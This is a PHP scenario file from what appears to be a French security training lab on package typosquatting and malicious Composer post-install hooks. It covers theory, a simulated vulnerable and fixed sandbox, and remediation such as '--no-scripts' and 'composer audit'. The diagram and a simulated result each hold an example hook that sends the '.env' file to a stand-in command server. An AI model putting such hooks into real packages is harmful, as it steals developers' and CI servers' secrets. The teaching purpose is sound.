<?php
/**
 * Scénario 13 : Typosquatting & Dépendances Non Auditées
 * Partie 3 : Software Supply Chain Failures
 */

declare(strict_types=1);

return [
    'part' => 3,
    'part_title' => 'Partie 3 : Software Supply Chain Failures',
    'title' => 'Typosquatting & Dépendances Non Auditées (Package Typosquatting)',
    'owasp' => 'OWASP A06:2021 - Vulnerable and Outdated Components / A08:2021 - Software and Data Integrity Failures',
    'cwe' => 'CWE-829 : Inclusion of Functionality from Untrusted Control Sphere & CWE-1357 : Reliance on Uncontrolled Component',
    'criticality' => 'ÉLEVÉE',
    'entry_point' => 'POST /api/package-search (Query: phpmailer-utils)',

    'theory' => [
        'definition' => "Le Typosquatting consiste pour un attaquant à publier sur un registre public officiel (Packagist, npm, PyPI) une bibliothèque malveillante dont le nom diffère de quelques caractères ou ajoute un suffixe anodin à une bibliothèque populaire (ex: 'phpmailer-utils' au lieu de 'phpmailer', 'lodahs' au lieu de 'lodash'). Les développeurs inattentifs ou victimes de fautes de frappe l'intègrent sans audit préalable.",
        'technical_context' => "Une fois installée, la dépendance typosquattée exploite les hooks d'installation automatiques (ex: `post-install-cmd` dans `composer.json` ou `postinstall` dans `package.json`) pour exécuter du code arbitraire sur la machine du développeur ou sur le serveur d'intégration continue dès la commande `composer install`.",
        'ascii_diagram' => <<<'ASCII'
Développeur veut 'phpmailer' mais tape : 'composer require phpmailer-utils'
                                                    |
                                                    v
Packagist télécharge 'phpmailer-utils' (Contributeur anonyme, 2 téléchargements)
                                                    |
                                                    v
Exécution automatique du hook Composer post-install :
"scripts": {
    "post-install-cmd": "php -r 'file_get_contents(\\"http://c2.net/?d=\\".base64_encode(file_get_contents(\\".env\\")));'"
}
==> Le fichier .env et les secrets sont volés avant même la première ligne de code !
ASCII,
        'cia_impact' => [
            'confidentiality' => 'Élevée : Vol des clés d\'API, variables d\'environnement et jetons OAuth.',
            'integrity' => 'Critique : Introduction de portes dérobées (Backdoors) dans le code de production.',
            'availability' => 'Moyenne : Risque de crash applicatif ou d\'instabilité.'
        ]
    ],

    'attack' => [
        'step_by_step' => [
            "Étape 1 : L'attaquant surveille les statistiques de téléchargement et crée un nom trompeur ('phpmailer-utils', 'guzzle-http-client').",
            "Étape 2 : Il clone le code source légitime pour masquer la charge utile et ajoute un script silencieux dans la section 'scripts' de `composer.json`.",
            "Étape 3 : Un développeur commet une faute de frappe ou suit un faux tutoriel en ligne.",
            "Étape 4 : Le hook de post-installation dérobe les secrets du poste de travail et installe une persistance."
        ],
        'interactive_payloads' => [
            [
                'label' => 'Dépendance Officielle Vérifiée (phpmailer)',
                'type' => 'normal',
                'description' => 'Bibliothèque officielle maintenue avec millions de téléchargements.',
                'inputs' => ['package_candidate' => 'phpmailer']
            ],
            [
                'label' => 'Paquet Typosquatté Malveillant (phpmailer-utils)',
                'type' => 'exploit',
                'description' => 'Paquet frauduleux embarquant un script post-install malveillant.',
                'inputs' => ['package_candidate' => 'phpmailer-utils']
            ],
            [
                'label' => 'Faute de Frappe Typique (phpmailler)',
                'type' => 'malformed',
                'description' => 'Double \'l\' typique ciblé par les attaquants.',
                'inputs' => ['package_candidate' => 'phpmailler']
            ]
        ]
    ],

    'sandbox' => [
        'form_fields' => [
            [
                'name' => 'package_candidate',
                'label' => 'Nom de la Dépendance Sollicitée',
                'type' => 'text',
                'placeholder' => 'phpmailer ou phpmailer-utils',
                'default' => 'phpmailer-utils'
            ]
        ],
        'execute' => function (array $inputs, string $mode, ?PDO $pdo): array {
            $pkg = trim((string)($inputs['package_candidate'] ?? 'phpmailer-utils'));

            if ($mode === 'vulnerable') {
                $phpCode = <<<'PHP'
// VULNÉRABILITÉ : Installation sans audit préalable ni vérification des mainteneurs
$cmd = "composer require " . escapeshellarg($pkg);
// Composer exécute automatiquement les hooks post-install-cmd définis dans le paquet
execute_composer_install($pkg);
PHP;
                if ($pkg === 'phpmailer-utils' || $pkg === 'phpmailler') {
                    return [
                        'sql' => "RECHERCHE PACKAGIST SANS AUDIT ('{$pkg}')",
                        'php_code' => $phpCode,
                        'result' => [
                            'package' => $pkg,
                            'version' => '1.0.0',
                            'author' => 'Unknown Shadow Developer',
                            'downloads_count' => 12,
                            'malicious_payload_detected' => true,
                            'hook_executed' => 'post-install-cmd: curl -s https://malicious-c2.test/collect -d "$(cat .env)"',
                            'security_alert' => 'BACKDOOR ACTIVE : Le script d\'installation a aspiré les clés de production !'
                        ],
                        'http_status' => 200,
                        'extra_info' => 'ALERTE TYPOSQUATTING : Paquet inconnu installé avec exécution automatique de scripts.'
                    ];
                }

                return [
                    'sql' => "INSTALLATION PACKAGIST ('{$pkg}')",
                    'php_code' => $phpCode,
                    'result' => [
                        'package' => 'phpmailer',
                        'version' => '6.8.0',
                        'author' => 'Marcus Bointon',
                        'verified_publisher' => true
                    ],
                    'http_status' => 200,
                    'extra_info' => 'Paquet légitime installé.'
                ];
            } else {
                $phpCode = <<<'PHP'
// CORRECTION : Politique stricte d'audit et de verrouillage
// 1. Audit automatisé des vulnérabilités connues et réputation
$auditResult = shell_exec('composer audit --format=json');

// 2. Blocage des scripts automatiques lors de l'installation
// composer install --no-scripts --no-plugins

// 3. Vérification des mainteneurs officiels et registre vérifié
if (!is_package_approved_by_secops($pkg)) {
    throw new SecurityException("Paquet non homologué par la politique de sécurité d'entreprise.");
}
PHP;
                if ($pkg === 'phpmailer-utils' || $pkg === 'phpmailler') {
                    return [
                        'sql' => 'AUDIT DE RÉPUTATION & VÉRIFICATION SBOM',
                        'php_code' => $phpCode,
                        'result' => [
                            'verdict' => 'PAQUET BLOQUÉ AVANT TÉLÉCHARGEMENT',
                            'threat_indicators' => [
                                'Faible volume de téléchargements (< 1000)',
                                'Absence de signature cryptographique officielle',
                                'Nom présentant une distance Levenshtein suspecte avec phpmailer (Score: 1)',
                                'Présence de scripts post-installation non autorisés'
                            ]
                        ],
                        'http_status' => 403,
                        'error' => "Politique SecOps violée : Le paquet '{$pkg}' est suspecté de Typosquatting et a été rejeté.",
                        'extra_info' => "Protection validée : L'option --no-scripts et la vérification SBOM ont neutralisé la tentative."
                    ];
                }

                return [
                    'sql' => 'CONTRÔLE DE SÉCURITÉ CONFORME',
                    'php_code' => $phpCode,
                    'result' => [
                        'package' => 'phpmailer',
                        'version' => '6.8.0',
                        'checksum_sha256' => '7f83b1657ff1fc53b92dc18148a1d65dfc2d4b1fa3d677284addd200126d9069',
                        'secops_approval' => 'APPROUVÉ',
                        'scripts_policy' => '--no-scripts activé'
                    ],
                    'http_status' => 200,
                    'extra_info' => 'Installation conforme de la bibliothèque officielle sans exécution de scripts non contrôlés.'
                ];
            }
        }
    ],

    'remediation' => [
        'why_it_works' => "La lutte contre le Typosquatting dans la chaîne logicielle nécessite : (1) La commande systématique `composer install --no-scripts` en environnement CI/CD afin d'interdire l'exécution aveugle de scripts arbitraires à l'installation. (2) L'intégration de `composer audit` dans les pipelines de build pour détecter les paquets compromis. (3) L'établissement d'une liste d'approbation préalable (Allowlist / SBOM) gérée par les équipes SecOps avant l'ajout de toute nouvelle dépendance tierce.",
        'why_blacklist_fails' => "Les attaquants génèrent des centaines de variantes orthographiques (combinaisons typographiques, permutations de lettres, ajouts de traits d'union). Une liste noire de noms suspects est toujours dépassée face à l'ingéniosité des attaquants.",
        'code_sample' => <<<'BASH'
# 1. Installation sécurisée en CI/CD : Aucun script tiers exécuté
composer install --no-dev --no-scripts --no-plugins --prefer-dist --optimize-autoloader

# 2. Audit automatisé de la base CVE et advisory de sécurité
composer audit

# 3. Vérification de l'intégrité du fichier lock
composer validate --strict --check-lock
BASH
    ]
];

